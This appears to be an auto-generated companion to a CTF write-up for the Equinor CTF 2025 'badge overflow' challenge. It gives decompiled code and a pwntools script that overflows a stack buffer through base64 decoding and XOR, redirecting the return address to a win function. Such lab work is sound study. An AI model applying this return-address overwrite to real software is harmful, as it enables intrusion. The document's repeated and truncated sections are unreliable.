# badge overflow

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-71C23CC98D60367D`
> Repository: ept-team/equinor-ctf-2025
> Original path: writeups/pwn/Badge Overflow/RumbleInTheJungle/README.md
> Source: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/pwn/Badge%20Overflow/RumbleInTheJungle/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Equinor CTF 2025
**Difficulty:** 

## Description

As for the original payload and chal, the orignal payload was meant to be scanned and decrypted without editing, so by simply taking the data, and decoding + xor-ing with the static key in cyberchef, it would simply spit out the flag to the original chal <REDACTED_FLAG>

## Concept

As for the original payload and chal, the orignal payload was meant to be scanned and decrypted without editing, so by simply taking the data, and decoding + xor-ing with the static key in cyberchef, it would simply spit out the flag to the original chal <REDACTED_FLAG>

## Objective

Reproduce the documented solution for badge overflow and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- initial look
- read_badges.py
- badge_decryptor
- badge_decryptor (command 2)

## Tools

python, pwntools, file, cyberchef

## Phases

### analysis: initial look

Uppon arrival for the physical EPT CTF we were presented with NFC badges. These badges contained a text record with some base64 data in it. The initial base64 content was: There was also a physical station present at the CTF where you could get this data decoded. The original card data contained a simple flag, which the station would decrypt and present for you. More about that later. I did not look into this callenge, i jumped straight at the badge overflow pwn chall, in the hopes of getting a

Documented artifact:
DHBoSHdYAAJCF3p/SAN/HwRSLRd9Rw1QFAczFkIIJURjA0Y0IicxBw==

### analysis: read_badges.py

The python file was very simple: It simple read the first text record from the card, and then sent that as stdin to badge_decryptor

**Expected:** import subprocess

from acr122u import read_card

def process_card(card_data):
    result = subprocess.run(
        ["./badge_decryptor"],
        input=card_data.encode(),
        capture_output=True,
    )
    print(result.stdout.decode())
    if result.stderr:
        print(result.stderr.decode())

if __name__ == "__main__":
    while True:
        card_data = read_card()
        process_card(card_data)

### exploitation: badge_decryptor

badge_decryptor was an ELF executable that would read and decode the text record. It contained debug symbols, and had neither PIE nor did it have a stack canary. So allready from a first glance this would seem like a stack based challenge. uppon initially opening it in a decompiler, the symbol solve_challenge popped out as interesting, as it would run a binary challenge-submitter which most likely would give out the flag. i did not have challenge-submitter, so i made a small shell script to mimi

Documented artifact:
004011d6    void solve_challenge() __noreturn
004011da        int64_t rbp
004011da        int64_t var_8 = rbp
004011e9        system(line: "./challenge-submitter")
004011f3        exit(status: 0)
004011f3        noreturn

**Expected:** RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified     Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   44 Symbols        No    0    badge-decryptor

### exploitation: badge_decryptor (command 2)

badge_decryptor was an ELF executable that would read and decode the text record. It contained debug symbols, and had neither PIE nor did it have a stack canary. So allready from a first glance this would seem like a stack based challenge. uppon initially opening it in a decompiler, the symbol solve_challenge popped out as interesting, as it would run a binary challenge-submitter which most likely would give out the flag. i did not have challenge-submitter, so i made a small shell script to mimi

```bash
#!/bin/sh
echo "some flag here!!!"
```

**Expected:** RELRO           STACK CANARY      NX            PIE             RPATH      RUNPATH      Symbols         FORTIFY Fortified     Fortifiable     FILE
Partial RELRO   No canary found   NX enabled    No PIE          No RPATH   No RUNPATH   44 Symbols        No    0    badge-decryptor

### exploitation: data decoding

the main function of the decryptor looked like it simply base64 decodes the input, then xor-s it into an output buffer, and then prints the buffer The function read into the input buffer is safe and fine, but 0x64 bytes of base64 become become 0x4b bytes of data, not 0x28. This means that a large enough input would overflow the stack frame, and allow us to overwrite the return pointer. The input data was XORed though, so the input would have to be as well

Documented artifact:
0040140a    int32_t main(int32_t argc, char** argv, char** envp)
00401419        char output[0x28]
00401419        __builtin_memset(dest: &output, ch: 0, count: 0x28)
00401441        char input[0x64]
00401441        __builtin_memset(dest: &input, ch: 0, count: 0x64)
00401441        
004014d2        if (fgets(buf: &input, n: 0x64, fp: stdin) == 0)
004014de            puts(str: "Failed to read input")
004014e3            return 1
004014e3        
00401518        xor_decrypt(input: &output, len: sx.q(base64_decode(&input, &output)))
00401533        printf(format: "%.40s\n", &output)
00401538        return 2

**Expected:** output buffer, and then prints the buffer The function read into the input buffer is safe and fine, but 0x64 bytes of base64 become become 0x4b bytes of data, not 0x28.

### analysis: data XOR

here is the decomp for the XOR function: It is pretty clear to see that it simply xor-s the buffer with a static key, we could then just do the same to our input

Documented artifact:
00401384    void* xor_decrypt(int64_t input, int64_t len)
00401404        void* i
00401404
00401404        for (i = nullptr; i u< len; i += 1)
004013f5            *(i + input) ^= *(i u% 0xa + "I <3 klarz")
004013f5        
00401409        return i

### exploitation: exploitation

Seeing as there were no good protections we can then simply overwrite the return pointer to the solve_challenge function and then get the flag. To make things simple, and not have to work out the correct offsett for the return pointer, i simply filled the entire available space with addresses to the win function. Here is the script i used to generate the data: and then to test on my local machin i could simply run python3 solve.py | badge-decryptor and get the output: clearly the payload worked,

```python
from pwn import *
import base64

def xor_encode(data, key):
    """XOR encode data with a key string. cooked up by AI"""
    return bytes(a ^ b for a, b in zip(data, key.encode() * len(data)))

WIN = 0x004011d6
payload =xor_encode(p64(WIN) * 19, "I <3 klarz")
print(base64.b64encode(payload).decode())
```

**Expected:** �@
some flag here!!!

## Source

- Repository: `ept-team/equinor-ctf-2025`
- Path: `writeups/pwn/Badge Overflow/RumbleInTheJungle/README.md`
- Commit: `98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d`
- URL: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/pwn/Badge%20Overflow/RumbleInTheJungle/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
